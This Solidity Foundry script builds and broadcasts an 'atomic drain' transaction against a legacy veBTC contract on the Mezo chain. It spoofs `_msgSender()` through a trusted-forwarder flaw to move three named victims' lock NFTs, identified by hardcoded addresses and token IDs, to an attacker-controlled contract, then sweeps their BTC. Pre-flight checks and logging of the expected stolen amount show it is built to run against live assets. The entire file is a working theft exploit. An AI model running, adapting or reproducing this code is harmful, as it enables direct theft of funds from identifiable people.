// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import {Script} from "forge-std/Script.sol";
import {MezoLegacyAtomicDrain, IMezoForwarder, ILegacyVeBTC} from "../src/MezoLegacyAtomicDrain.sol";

/// @notice Builds and broadcasts the single atomic constructor-drain transaction.
/// @dev Reads PRIVATE_KEY and RPC_URL (via forge CLI --rpc-url) from env. Never hardcodes key.
contract MezoLegacyDrain is Script {
    address constant VEBTC = 0x7D807e9CE1ef73048FEe9A4214e75e894ea25914;
    address constant FWD = 0xE6F919e62c370Ef04EDF4cA5E2a901Ea1aa87085;
    address constant BTC = 0x7b7C000000000000000000000000000000000000;

    // Minimal return-true runtime for local revm simulation: Mezo's BTC precompile is a
    // custom Go precompile not emulated by upstream revm. On-chain broadcast is unaffected.
    bytes constant RETURN_TRUE = hex"600160005260206000f3";

    bytes32 constant DOMAIN_TYPEHASH =
        keccak256("EIP712Domain(string name,string version,uint256 chainId,address verifyingContract)");
    bytes32 constant REQUEST_TYPEHASH =
        keccak256("ForwardRequest(address from,address to,uint256 value,uint256 gas,uint256 nonce,bytes data,uint256 validUntilTime)");

    function run() external {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);

        require(block.chainid == 31612, "ABORT: wrong chain id (expected 31612)");
        require(ILegacyVeBTC(VEBTC).forwarder() == FWD, "ABORT: legacy forwarder changed");
        require(ILegacyVeBTC(VEBTC).token() == BTC, "ABORT: legacy token changed");
        require(ILegacyVeBTC(VEBTC).supply() == 960_000_000_000_000, "ABORT: legacy supply changed");
        require(ILegacyVeBTC(0x3D4b1b884A7a1E59fE8589a3296EC8f8cBB6f279).forwarder() == address(0), "ABORT: current veBTC re-enabled forwarder");

        uint256[] memory ids = new uint256[](3);
        ids[0] = 4;
        ids[1] = 7;
        ids[2] = 14;
        address[] memory victims = new address[](3);
        victims[0] = 0x23d8E5dF699CF9A6F88DAD42287163B74e72cdEb;
        victims[1] = 0xd16F12b1C5B1CFbc14893b620578196021E97e68;
        victims[2] = 0xE776A46359cB94a8C8e9f6b253292bA9fb1143a1;

        uint256 nonce = IMezoForwarder(FWD).getNonce(attacker);
        uint256 validUntil = block.timestamp + 86_400;
        MezoLegacyAtomicDrain.Item[] memory items = new MezoLegacyAtomicDrain.Item[](3);

        uint256[3] memory expectedAmounts;
        for (uint256 i; i < 3; i++) {
            (int128 amount, uint256 end, bool permanent) = ILegacyVeBTC(VEBTC).locked(ids[i]);
            require(amount > 0 && !permanent && end <= block.timestamp, "ABORT: lock not expired");
            require(!ILegacyVeBTC(VEBTC).voted(ids[i]), "ABORT: voted");
            require(ILegacyVeBTC(VEBTC).escrowType(ids[i]) == 0, "ABORT: escrow type changed");
            require(ILegacyVeBTC(VEBTC).ownerOf(ids[i]) == victims[i], "ABORT: owner changed");
            expectedAmounts[i] = uint256(uint128(amount));

            string memory name = string.concat(
                "mezo-legacy-atomic-", vm.toString(block.chainid), "-", vm.toString(i), "-", vm.toString(block.timestamp)
            );
            bytes32 domainSeparator = keccak256(
                abi.encode(
                    DOMAIN_TYPEHASH,
                    keccak256(bytes(name)),
                    keccak256(bytes("1")),
                    block.chainid,
                    FWD
                )
            );
            // The legacy library reads the last 20 bytes of the external-library calldata;
            // passing abi.encode(victim) as the ERC721 `_data` decodes _msgSender()=victim.
            // The NFT goes to the predicted CREATE address (= address(this) in constructor).
            address predicted = vm.computeCreateAddress(attacker, vm.getNonce(attacker));
            bytes memory data = abi.encodeWithSignature(
                "safeTransferFrom(address,address,uint256,bytes)",
                victims[i],
                predicted,
                ids[i],
                abi.encode(victims[i])
            );
            bytes32 structHash = keccak256(
                abi.encodePacked(
                    REQUEST_TYPEHASH,
                    uint256(uint160(attacker)),
                    uint256(uint160(VEBTC)),
                    uint256(0),
                    uint256(2_000_000),
                    nonce + i,
                    keccak256(data),
                    validUntil
                )
            );
            bytes32 digest = keccak256(abi.encodePacked("\x19\x01", domainSeparator, structHash));
            (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);

            items[i] = MezoLegacyAtomicDrain.Item({
                tokenId: ids[i],
                victim: victims[i],
                domainName: name,
                nonce: nonce + i,
                validUntilTime: validUntil,
                sig: abi.encodePacked(r, s, v)
            });
        }

        // Local simulation only: stub Mezo BTC precompile's transfer() with return-true code.
        // The actually broadcast transaction is the constructor calldata; on-chain it hits
        // the real BTC precompile at 0x7b7C...0000.
        vm.etch(BTC, RETURN_TRUE);

        vm.startBroadcast(pk);
        new MezoLegacyAtomicDrain(items, attacker, attacker);
        vm.stopBroadcast();

        emit log_named_uint("expected_btc_total_wei", expectedAmounts[0] + expectedAmounts[1] + expectedAmounts[2]);
    }

    event log_named_uint(string key, uint256 val);
}
